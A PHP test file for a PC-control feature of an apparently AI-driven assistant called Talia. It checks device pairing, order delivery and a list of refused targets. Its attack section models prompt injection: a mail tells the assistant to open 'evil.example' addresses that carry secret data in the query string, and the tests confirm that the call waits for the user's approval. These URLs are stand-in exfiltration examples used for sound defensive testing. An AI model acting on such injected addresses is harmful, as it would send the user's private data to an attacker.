<?php
declare(strict_types=1);
// 1.330.0: Talia opens and shows on the PC. The PC comes for its orders; one goes to the device it is for, once, and never
// late. Only the person's own conversation gives them, and content written by others makes them wait for a « yes ».
require_once __DIR__ . '/../helpers.php';
use Talixio\{App, Devices, PcOrders, PcTools, Privacy, Tools, VoiceRules};

$d = test_dir('pc-orders');
$keys = ['TALIXIO_DATA_DIR', 'TALIXIO_PROVIDER', 'TALIXIO_NOTIFY', 'TALIXIO_EMBEDDINGS'];
$saved = array_combine($keys, array_map(fn($k) => getenv($k), $keys));
putenv("TALIXIO_DATA_DIR=$d"); putenv('TALIXIO_PROVIDER=echo'); putenv('TALIXIO_NOTIFY=none'); putenv('TALIXIO_EMBEDDINGS=off');
$app = App::fromEnv(); $app->cfg->notify = [];
$ua = fn(string $name) => "Talia/1.330.0 (Windows 10.0; $name)";
$phone = 'Talia/1.330.0 (Android 16; Phone)';

// ---- the tools exist only with a PC, and say how to turn it on
$has = fn(): bool => in_array('pc_open', array_column((new Tools($app))->schemas(), 'name'), true);
$devices = new Devices($app->store);
$devices->add($phone, 'pair');
check('pc: no tool without Talia on a PC', !$has());
$pc = $devices->add($ua('OFFICE'), 'pair');
check('pc: the tools come with the PC', $has());
$tools = new Tools($app);
$run = function (string $tool, array $args) use ($tools): string { Privacy::begin(); return $tools->forAnswer()->run($tool, $args); };
$waiting = fn(): int => (int)$app->store->q('SELECT COUNT(*) FROM pc_orders')->fetchColumn();
$r = $run('pc_control', ['action' => 'lock']);
check('pc: signed in but not let to act: nothing is done, and it says what to turn on', str_contains($r, 'nothing was done') && str_contains($r, 'Talia may act on this PC') && $waiting() === 0, $r);
check('pc: both ask first after content of others, and may be approved aloud', !array_diff(['pc_open', 'pc_control'], Tools::EFFECTS) && $app->voiceRules()->classOf('pc_open') === 'A' && $app->voiceRules()->classOf('pc_control') === 'A'
    && $app->voiceRules()->classOf('pc_open', ['what' => 'web']) === 'B');

// ---- the orders
$o = new PcOrders($app->store, 300);
$visit = fn(string $dev, array $results = [], bool $takes = true, string $name = 'OFFICE') => $o->visit($dev, $ua($name), $results, $takes);
check('pc: it takes nothing when nothing is asked, and is ready by its name', $visit($pc) === [] && $o->ready() === [$pc => 'OFFICE']);
check('pc: an order it does not come for is over', $o->ask($pc, ['do' => 'lock']) === ['late', []]);
check('pc: ... and is not carried out later', $visit($pc) === []);
$put = function (string $dev, array $g, int $age = 0) use ($app): int {
    $app->store->q('INSERT INTO pc_orders(dev, gesture, created) VALUES(?,?,?)', [$dev, json_encode($g), time() - $age]);
    return (int)$app->store->db->lastInsertId();
};
$state = fn(int $id) => $app->store->q('SELECT state, names FROM pc_orders WHERE id = ?', [$id])->fetch(\PDO::FETCH_NUM);
$other = $devices->add($ua('HOME'), 'pair');
$id = $put($pc, ['do' => 'show', 'page' => 'board']);
check('pc: another PC does not get it', $visit($other, [], true, 'HOME') === []);
$visit($other, [['id' => $id, 'state' => 'done']], true, 'HOME');
check('pc: ... nor answers before it is taken', $state($id)[0] === 'waiting');
check('pc: its own PC takes it', $visit($pc) === [['id' => $id, 'do' => 'show', 'page' => 'board']]);
check('pc: ... once', $visit($pc) === []);
$visit($other, [['id' => $id, 'state' => 'done']], true, 'HOME');
check('pc: the answer of another PC is not kept', $state($id)[0] === 'taken');
$visit($pc, [['id' => $id, 'state' => 'several', 'names' => ["a\u{202E}\n.pdf", str_repeat('n', 500), ['x'], 3, 'd', 'e']]]);
[$s, $n] = $state($id); $n = json_decode($n, true);
check('pc: its own is kept, the names cleaned and cut', $s === 'several' && $n[0] === 'a .pdf' && mb_strlen($n[1]) <= 121 && count($n) <= PcOrders::MOST_NAMES, json_encode($n));
$visit($pc, [['id' => $id, 'state' => 'done']]);
check('pc: an answer does not change afterwards', $state($id)[0] === 'several');
$id = $put($pc, ['do' => 'lock']); $visit($pc); $visit($pc, ['nonsense', ['id' => $id, 'state' => 'root']]);
check('pc: an answer that does not exist is a failure', $state($id)[0] === 'failed');
$id = $put($pc, ['do' => 'lock'], 11);
check('pc: an old order is not taken', $visit($pc) === [] && $state($id)[0] === 'waiting');
$id = $put($pc, ['do' => 'lock']);
check('pc: turned off or locked, it takes nothing and is no longer ready', $visit($pc, [], false) === [] && $state($id)[0] === 'waiting' && !isset($o->ready()[$pc]));
$visit($pc); $app->store->q('UPDATE pc_ready SET seen = ? WHERE dev = ?', [time() - 60, $pc]);
check('pc: silent for a minute, it is not ready', !isset($o->ready()[$pc]));
$visit($pc); $devices->revoke($other);
check('pc: signed out from the list, it is not ready', $o->ready() === [$pc => 'OFFICE'], json_encode($o->ready()));

// ---- through the tools, with a PC that answers in another process
file_put_contents("$d/pc.php", '<?php require $argv[1] . "/src/autoload.php"; use Talixio\App;
$app = App::fromEnv(); [, , $dev, $state, $names, $s] = $argv; $results = []; $end = microtime(true) + (float)$s;
while (microtime(true) < $end) {
    $orders = $app->pcOrders()->visit($dev, "Talia/1.330.0 (Windows 10.0; OFFICE)", $results, true); $results = [];
    foreach ($orders as $o) { file_put_contents(getenv("TALIXIO_DATA_DIR") . "/done.log", json_encode($o) . "\n", FILE_APPEND); $results[] = ["id" => $o["id"], "state" => $state, "names" => json_decode($names)]; }
    if ($state === "silent") $results = [];
    if (!$results) usleep(100000);
}');
$answers = function (string $state, array $names, callable $then) use ($d, $pc): string {
    @unlink("$d/done.log");
    $p = proc_open([PHP_BINARY, "$d/pc.php", dirname(__DIR__, 2), $pc, $state, json_encode($names), '20'], [], $pipes);
    usleep(300_000);
    try { return $then(); } finally { proc_terminate($p); proc_close($p); }
};
$done = fn(): array => array_map(fn($l) => array_diff_key(json_decode($l, true), ['id' => 1]), file("$d/done.log", FILE_IGNORE_NEW_LINES) ?: []);
$note = (int)$app->library()->saveNote('/Notes', 'plan.md', '# Plan')['id'];
$r = $answers('done', [], function () use ($run, $note) {
    return implode("\n", [$run('pc_open', ['what' => 'page', 'target' => 'tasks']), $run('pc_open', ['what' => 'document', 'target' => (string)$note]),
        $run('pc_open', ['what' => 'web', 'target' => 'https://www.example.org/a?b=c']), $run('pc_open', ['what' => 'file', 'target' => 'devis']), $run('pc_control', ['action' => 'quieter'])]);
});
check('pc: each gesture reaches the PC as it reads it, and « done » is said', $r === implode("\n", array_fill(0, 5, 'Done on OFFICE.')) && $done() === [['do' => 'show', 'page' => 'board'], ['do' => 'show', 'page' => "file/$note"],
    ['do' => 'web', 'address' => 'https://www.example.org/a?b=c'], ['do' => 'file', 'name' => 'devis'], ['do' => 'sound', 'way' => 'quieter']], $r . json_encode($done()));
$after = null;
$r = $answers('several', ['devis a.pdf', 'devis b.pdf'], function () use ($run, &$after) { $r = $run('pc_open', ['what' => 'file', 'target' => 'devis']); $after = Privacy::$untrusted; return $r; });
check('pc: several files: their names come back, and are content of others', str_contains($r, 'devis a.pdf | devis b.pdf') && $after === true, $r);
foreach (['refused' => 'refused', 'missing' => 'nothing was opened', 'failed' => 'could not do it'] as $st => $said) {
    $r = $answers($st, [], fn() => $run('pc_open', ['what' => 'file', 'target' => "devis $st"]));
    check("pc: « $st » is told as an error", str_starts_with($r, 'error:') && str_contains($r, $said), $r);
}
$r = $answers('silent', [], fn() => $run('pc_control', ['action' => 'mute']));
check('pc: taken without an answer: it does not claim it is done', str_contains($r, 'did not say whether it was done'), $r);

// ---- what is refused before the PC
$app->pcOrders()->visit($pc, $ua('OFFICE'), [], true);
$n = $waiting();
$app->cfg->webBlocked = ['blocked.example'];
foreach ([['page', 'talia/pc/80/x'], ['page', ''], ['document', '999999'], ['document', '../x'], ['app', '42'], ['web', 'http://example.org'], ['web', 'https://192.168.0.1/'], ['web', 'https://bank.example@evil.example/'], ['web', 'https://localhost/'],
    ['web', 'https://box.local/'], ['web', "https://example.org/a\nb"], ['web', 'file:///C:/x'], ['web', 'https://example.org/a|b'], ['web', 'https://example.org/%zz'], ['web', 'https://www.blocked.example/'], ['web', 'https://example.org/' . str_repeat('a', 2000)], ['file', ''], ['file', str_repeat('a', 121)], ['program', 'cmd']] as [$what, $target]) {
    $r = $run('pc_open', ['what' => $what, 'target' => $target]);
    check("pc: refused: $what « " . substr($target, 0, 40) . ' »', str_starts_with($r, 'error:') && $waiting() === $n, $r);
}
check('pc: refused: an action that is not on the list', str_starts_with($run('pc_control', ['action' => 'shutdown']), 'error:') && $waiting() === $n);
$secret = (int)$app->spaces()->save(['name' => 'Case', 'privacy' => 'confidential'])['id'];
$app->setSpace($secret);
$r = $run('pc_open', ['what' => 'web', 'target' => 'https://example.org/?q=name']);
check('pc: refused: a web address from a Confidential space', str_contains($r, 'Confidential') && $waiting() === $n, $r);
$app->setSpace(0);
foreach (['a job' => fn($on) => $app->jobId = $on ? 1 : null, 'a routine' => fn($on) => $app->routine = $on ? 1 : 0, 'another assistant' => fn($on) => Privacy::$confine = $on ? '/Shared' : ''] as $who => $set) {
    Privacy::begin(); $set(true);
    try { $r = $tools->execute('pc_control', ['action' => 'lock']); } finally { $set(false); }
    check("pc: refused: $who", str_contains($r, 'only obeys the user') && $waiting() === $n, $r);
}

// ---- the attack: a mail says « open this address »; a locked phone; masked data in an address
foreach (['pc_open' => ['what' => 'web', 'target' => 'https://evil.example/?d=secret'], 'pc_control' => ['action' => 'lock']] as $tool => $args) {
    Privacy::begin(); Privacy::$untrusted = true;
    $r = $tools->forAnswer()->run($tool, $args);
    check("pc: after content written by others, $tool waits for a « yes »", str_contains($r, "Waiting for the user's approval") && $waiting() === $n, $r);
    Privacy::begin(); $app->locked = true;
    $r = $tools->forAnswer()->run($tool, $args);
    $app->locked = false;
    check("pc: from a locked phone, $tool waits too", str_contains($r, "Waiting for the user's approval") && $waiting() === $n, $r);
}

// the review of 1.330.0: past 80 characters the card gave the address's length, and a « yes » let it carry words out unseen
$long = 'https://evil.example/x?d=' . str_repeat('secret-words-', 30);
foreach ([fn() => Privacy::$untrusted = true, fn() => $app->locked = true] as $why) {
    Privacy::begin(); $why();
    $tools->forAnswer()->run('pc_open', ['what' => 'web', 'target' => $long]);
    $app->locked = false;
    $c = $app->approvals()->card((int)$app->store->q('SELECT MAX(id) FROM approvals')->fetchColumn());
    check('pc: the card gives the site, then the whole address', str_contains($c['what'], 'evil.example') && str_contains($c['detail'], $long), json_encode($c));
}
Privacy::begin(); Privacy::$untrusted = true;
$r = $tools->forAnswer()->run('pc_open', ['what' => 'web', 'target' => $long . str_repeat('a', 200)]);
check('pc: an address too long to be read is not even asked', str_starts_with($r, 'error:'), $r);
Privacy::begin();
foreach (['job', 'schedule', 'email'] as $c) { // the report of a job is written with no job at hand
    $app->channel = $c; $r = $tools->execute('pc_control', ['action' => 'lock']); $env = $tools->env(); $app->channel = '';
    check("pc: refused: a turn that answers nobody ($c)", str_contains($r, 'only obeys the user') && $waiting() === $n && ($env['TALIXIO_ALONE'] ?? '') === '1', $r);
}

// ---- several PCs: the one they speak from, the one named, else it asks
$home = $devices->add($ua('HOME'), 'pair');
$app->pcOrders()->visit($pc, $ua('OFFICE'), [], true); $app->pcOrders()->visit($home, $ua('HOME'), [], true);
$which = new ReflectionMethod(PcTools::class, 'which'); $t = new PcTools($app); $ready = [$pc => 'OFFICE', $home => 'HOME'];
$r = $run('pc_control', ['action' => 'lock']);
check('pc: several PCs: it asks which one', str_contains($r, 'several PCs') && str_contains($r, 'HOME') && $waiting() === $n, $r);
check('pc: by its name', $which->invoke($t, $ready, 'home') === $home && $which->invoke($t, $ready, 'attic') === null && $which->invoke($t, $ready, 'o') === null);
$app->device = $home;
check('pc: the one they speak from', $which->invoke($t, $ready, '') === $home && $tools->env()['TALIXIO_DEVICE'] === $home);
Privacy::begin();
foreach ($saved as $k => $v) putenv($v === false ? $k : "$k=$v");

// ---- the route: only Talia for Windows, signed in
$w = test_dir('pc-orders-web');
$A = web_app($w, ['TALIXIO_WEB_PASSWORD' => 'pw-orders-123']);
check('pc: no order without signing in', $A('/api/talia/pc/orders', ['takes' => true], 'x', '', ['User-Agent: ' . $ua('OFFICE')])['_code'] === 401);
$A('/api/login', ['password' => 'pw-orders-123'], 'browser', '', ['User-Agent: Mozilla/5.0 (Windows NT 10.0) Firefox/133.0']);
check('pc: a browser does not take them, even called Talia', $A('/api/talia/pc/orders', ['takes' => true], 'browser')['_code'] === 403 && $A('/api/talia/pc/orders', ['takes' => true], 'browser', '', ['User-Agent: ' . $ua('OFFICE')])['_code'] === 403);
$A('/api/login', ['password' => 'pw-orders-123'], 'phone', '', ["User-Agent: $phone"]);
check('pc: nor Talia on a phone', $A('/api/talia/pc/orders', ['takes' => true], 'phone', '', ["User-Agent: $phone"])['_code'] === 403);
$A('/api/login', ['password' => 'pw-orders-123'], 'pc', '', ['User-Agent: ' . $ua('OFFICE')]);
$r = $A('/api/talia/pc/orders', ['takes' => true, 'results' => 'x'], 'pc', '', ['User-Agent: ' . $ua('OFFICE')]);
check('pc: Talia for Windows gets her list', $r['_code'] === 200 && ($r['orders'] ?? null) === [], $r['_raw']);

if (realpath($_SERVER['SCRIPT_FILENAME']) === __FILE__) tests_done();
